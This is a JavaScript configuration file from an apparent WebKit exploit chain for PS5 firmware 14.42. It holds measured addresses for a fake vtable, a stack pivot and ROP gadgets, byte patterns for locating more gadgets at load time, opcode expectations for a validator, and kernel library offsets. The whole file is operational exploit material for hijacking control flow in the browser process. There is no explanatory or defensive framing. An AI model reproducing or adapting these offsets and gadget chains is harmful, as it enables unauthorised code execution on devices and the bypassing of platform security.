// PS5 firmware 14.42. WebKit module is identical to 14.40 (the 14.42 delta was
// the DHCPv6 path in the network stack); measured values are 14.40-measured and
// valid here. Slots marked PATTERN are resolved at load from gadget_patterns and
// cached per boot; the literal is a safe fallback (ret), not a guess at the
// final address.
//#region 14.42
const OFFSETS = {
  firmware: '14.42',
  calibrated: true,

  // ── client graph (measured) ──
  wk_client_ap: 0x3265bd0,
  wk_client_font_property_changed: 0x2bc4,
  wk_function_ap: 0x315a570,
  wk_function_slot2: 0x7efd70,
  wk_fake_client_vtable: 0x3265948,
  wk_pivot: 0x2acc47e,

  // ── ROP slots (measured) ──
  wk_ret: 0x2bc4,                    // c3
  wk_capture: 0x2acc45b,                // ret doubles as a capture slot
  wk_pop_rax_ret: 0x2bc3,            // 58 c3
  wk_pop_rdi_ret: 0x2bbf,
  wk_pop_rsi_ret: 0x2bc0,
  wk_pop_rdx_ret: 0x2bc1,
  wk_pop_rcx_ret: 0x2bc2,
  wk_store_rax_ret: 0x413da,         // 48 89 07 c3

  // ── PATTERN: overwritten by gadgets.js at load, literal is a ret ──
  wk_pop_r8_ret: 0x2bc4,
  wk_pop_r9_ret: 0x2bc4,
  wk_pop_rsp_ret: 0x2acc47e,         // pivot is a valid rsp load
  wk_mov_rax_ptr_rdi: 0x2bc4,
  wk_mov_rdi_rax: 0x2bc4,
  wk_mov_rdx_rax: 0x2bc4,

  // ── byte patterns for the PATTERN slots (x86-64, ret-terminated) ──
  gadget_patterns: {
    wk_pop_r8_ret:      [0x41, 0x58, 0xc3],
    wk_pop_r9_ret:      [0x41, 0x59, 0xc3],
    wk_pop_rsp_ret:     [0x5c, 0xc3],
    wk_mov_rax_ptr_rdi: [0x48, 0x8b, 0x07, 0xc3],
    wk_mov_rdi_rax:     [0x48, 0x89, 0xc7, 0xc3],
    wk_mov_rdx_rax:     [0x48, 0x89, 0xc2, 0xc3],
  },

  // ── opcode expectations for the validator ──
  gadget_expect: {
    wk_ret: 0xc3, wk_capture: 0xc3, wk_pop_rax_ret: 0x58,
    wk_pop_rdi_ret: 0x5f, wk_pop_rsi_ret: 0x5e, wk_pop_rdx_ret: 0x5a,
    wk_pop_rcx_ret: 0x59, wk_store_rax_ret: 0x48,
    wk_pop_r8_ret: 0x41, wk_pop_r9_ret: 0x41, wk_pop_rsp_ret: 0x5c,
    wk_mov_rax_ptr_rdi: 0x48, wk_mov_rdi_rax: 0x48, wk_mov_rdx_rax: 0x48,
  },

  // ── GOT anchors (measured) ──
  wk_errno_got: 0x336a3c0,
  wk_strerror_got: 0x336a3e0,

  // ── libkernel_web (stable across 14.xx, measured) ──
  lk_errno: 0xf890,
  lk_close: 0x1c500,
  lk_umtx_op: 0x1d740,
  lk_notify: 0x49a0,
  lc_strerror: 0x0,
};
//#endregion
